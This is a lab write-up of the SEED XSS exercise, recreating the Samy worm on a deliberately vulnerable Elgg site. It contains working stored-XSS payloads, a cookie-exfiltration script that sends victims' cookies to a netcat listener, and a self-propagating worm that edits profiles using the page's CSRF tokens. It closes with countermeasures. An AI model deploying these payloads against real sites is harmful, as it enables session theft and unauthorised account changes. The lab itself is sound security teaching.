# XSS Lab: Samy Worm

**Aim:** The aim of this lab is to reproduce the XSS Samy Worm used to attack the MySpace social network in 2005.

The idea behind the attack is to exploit an XSS vulnerability to replicate a script through the simple visit of a specific user's profile (every infected profile). Even though the original script was apparently "harmless", since its main purpose was simply to add Samy as a friend, it demonstrates the capabilities of an attacker against an unaware and unprepared defender when exploiting this vulnerability. Its ability to automatically modify user profiles and replicate itself made it a serious security threat, regardless of the apparently harmless action it performed.

## 1. Probing the XSS vulnerability: alert window

I started the lab by probing the social network infrastructure, simply adding a small JavaScript fragment inside Samy's profile, in the *Brief Description* section (alert).

The aim is to display an alert window every time a user visits Samy's profile.

```javascript
<script>alert("You are surfing Samy's profile");</script>
```

**Note:** Since the script is placed in the *Brief Description* section of the profile, it also appears in the *Members* section, which displays all users of the social network.

![Alert from "Members" section](images/alert_members.png)

The text received by the Elgg server when Samy submits the profile update is interpreted as code (due to the intentionally vulnerable configuration introduced by the SEED Lab authors). In this case, it is interpreted as JavaScript and executed by the victim's browser.

## 2. Reading Cookies

In the *Brief Description* section, I inserted the following script:

```javascript
<script>alert("Your cookie is:" + document.cookie);</script>
```

Any user visiting Samy's profile or the *Members* section should see an alert window showing their own cookies. From Alice's point of view, the alert looks as follows:

![Alice's cookie](images/alice_cookie.png)

This clearly shows that the cookie is accessible through JavaScript, meaning that it is not protected by the `HttpOnly` attribute. With this countermeasure, client-side scripts cannot read the cookie through `document.cookie`.

This demonstrates that it is possible to access sensitive information without requiring any additional user interaction beyond visiting the attacker's profile.

## 3. Cookie Exfiltration

Even though the previous task allows the attacker to access the victim's cookies, it does not mean that the attacker can directly see them, since the alert is displayed only to the victim (the user visiting Samy's profile).

The aim of this task is to demonstrate how a victim's cookie could be transmitted to a server controlled by the attacker.

To achieve this, the attack relies on making the victim's browser issue an additional HTTP request to an external server, including data in the request.

The attacker can simply create a TCP listener with address `0.0.0.0` on port `5555` with the code:  

```bash
netcat -lknv 5555
```  

Inserting the following script in the *Brief Description* section of Samy's profile then:  

```javascript
<script>document.write('<img src=http://0.0.0.0:5555?c='
  + escape(document.cookie) + ' >');
</script>
```

any user searching for Samy or surfing the *Members* section is making his/her browser send the session cookie to the attacker (this time without any pop-up window).

![Cookie theft](images/alice_cookie_theft.png)

**Note:** From the victim's point of view, the web page may appear to keep loading while the request is pending, because the browser is trying to retrieve the image resource from the external server. If the server does not return a valid image, the resource cannot be displayed.

This task clearly demonstrates that cookies not protected by the `HttpOnly` attribute may be exposed to scripts running in the context of the vulnerable website.

## 4. Automatically Adding Samy as a Friend

The aim of this task is to start developing the Samy worm. At this stage, it does not self-propagate yet; it simply adds Samy to the friend list of any user visiting his profile.

To achieve this, I placed the script in the *About Me* section of Samy's profile.

```javascript
<script type = "text/javascript">
  window.onload = function() {
    var Ajax=null;
    var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
    var token="&__elgg_token="+elgg.security.token.__elgg_token;
    var sendurl = "/action/friends/add?friend=59"+ts+token;
    Ajax=new XMLHttpRequest();
    Ajax.open("GET", sendurl, true);
    Ajax.send();
  }
</script>
```

As shown in the image below, as soon as Alice visits Samy's profile, she automatically becomes his friend, without any further interaction.

![Alice is friend of Samy](images/alice_friendship.png)

### Questions

**Purpose of the `__elgg_ts` and `__elgg_token` parameters:**

These parameters are used as a countermeasure against CSRF (Cross-Site Request Forgery) attacks. They are checked whenever a request arrives, to make sure that it contains the expected security values.

- `__elgg_ts`: a timestamp associated with the request.
- `__elgg_token`: a security token used to verify the authenticity of the request.

**Why does CSRF protection fail against XSS?**

CSRF protection is designed to prevent external websites from accessing the application's internal security tokens. However, a script carefully injected into the legitimate domain (and therefore operating within the same origin) can also access security tokens exposed to JavaScript. Therefore, CSRF protection alone is not sufficient to protect against XSS.

**Text mode vs Editor mode:**

Text mode allows the user to enter content directly, while Editor mode provides a visual editing interface that may modify or filter the inserted content. In this lab, the difference between the two modes affects how HTML and JavaScript are handled. The possibility of performing the attack depends on the filtering and sanitization mechanisms applied by the application.

## 5. Modifying the victim's profile

In this task, the aim is to understand how to modify a user's profile as soon as the victim visits Samy's profile, instead of only modifying the friend list. This is necessary in order to make the script self-replicate in the next task.

I inserted the following script into the *About Me* section of Samy's profile:

```javascript
<script type="text/javascript">
  window.onload = function(){
    var userName="&name="+elgg.session.user.name;
    var guid="&guid="+elgg.session.user.guid;
    var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
    var token="&__elgg_token="+elgg.security.token.__elgg_token;
    //Construct the content of your url.
    var content=userName+guid+ts+token+"&description=ProfileModifiedBySamy";
    var samyGuid=59;
    var sendurl="/action/profile/edit";
    if(elgg.session.user.guid!=samyGuid) {
      //Create and send Ajax request to modify profile
      var Ajax=null;
      Ajax=new XMLHttpRequest();
      Ajax.open("POST", sendurl, true);
      Ajax.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
      Ajax.send(content);
      }
  }
</script>
```

It is then possible to modify another user's profile with the self-explanatory description I chose, just for the sake of the experiment.

![Alice's "About Me" section modified by Samy](images/alice_description.png)

### Question

**Why is the check `elgg.session.user.guid != samyGuid` important?**

Without this check, Samy's own profile would also be modified as soon as he visits it. This would cause the original worm code to be overwritten, preventing it from continuing to spread to other profiles.

## 6. Creating the XSS worm

In this final task, the aim is to reproduce the behaviour of the Samy MySpace worm using the techniques explored in the previous tasks.

I inserted the script into the *About Me* section of Samy's profile:

```javascript
<script type="text/javascript" id="worm">
  window.onload = function() {
    // Make the victim Samy's friend
    var Ajax=null;
    var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
    var token="&__elgg_token="+elgg.security.token.__elgg_token;
    var sendurl = "/action/friends/add?friend=59&"+ts+token;
    Ajax=new XMLHttpRequest();
    Ajax.open("GET", sendurl, true);
    Ajax.send();

    // Creating the worm
    var userName="&name="+elgg.session.user.name;
    var guid="&guid="+elgg.session.user.guid;
    //Construct the content of your url
    var headerTag = "<script id=\"worm\" type=\"text/javascript\">";
    var jsCode = document.getElementById("worm").innerHTML;
    var tailTag = "</" + "script>";
    var wormCode = encodeURIComponent(headerTag + jsCode + tailTag);
    var content=userName+guid+ts+token+"&description="+wormCode;
    var samyGuid=59;
    var sendurl="/action/profile/edit";
    if(elgg.session.user.guid!=samyGuid) {
      //Create and send Ajax request to modify profile
      var Ajax=null;
      Ajax=new XMLHttpRequest();
      Ajax.open("POST", sendurl, true);
      Ajax.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
      Ajax.send(content);
    }
  }
</script>
```

The result of this operation can be observed by first visiting Samy's profile with Alice's account and then visiting Alice's profile with Charlie's account.

As shown in the image below, Charlie becomes Samy's friend after visiting Alice's profile, without having to interact directly with the attacker's profile. This demonstrates that the worm can self-propagate.

![Charlie's friends list after Alice's profile visit](images/charlie_friends.png)

Charlie's profile now also contains the description already present in the *About Me* sections of both Alice and Samy. Therefore, Charlie's profile becomes another source of infection, allowing the worm to spread further across the social network.

## Final considerations

This lab demonstrates how a Stored XSS vulnerability can affect not only the confidentiality of information accessible through the browser, but also the integrity of user accounts and application data.

The main root cause is the failure to properly handle untrusted user input when it is rendered by the application. Instead of being treated as plain text or safely sanitized HTML, the injected content is interpreted as executable JavaScript.

The lab also shows that CSRF tokens alone cannot protect an application against XSS, because malicious scripts running in the same origin may access security information exposed to client-side code.

The main countermeasures include proper output encoding, HTML sanitization, the use of `HttpOnly` cookies, and a correctly configured Content Security Policy.

**Note on task 7:** Task 7 was optional and was intentionally not performed.
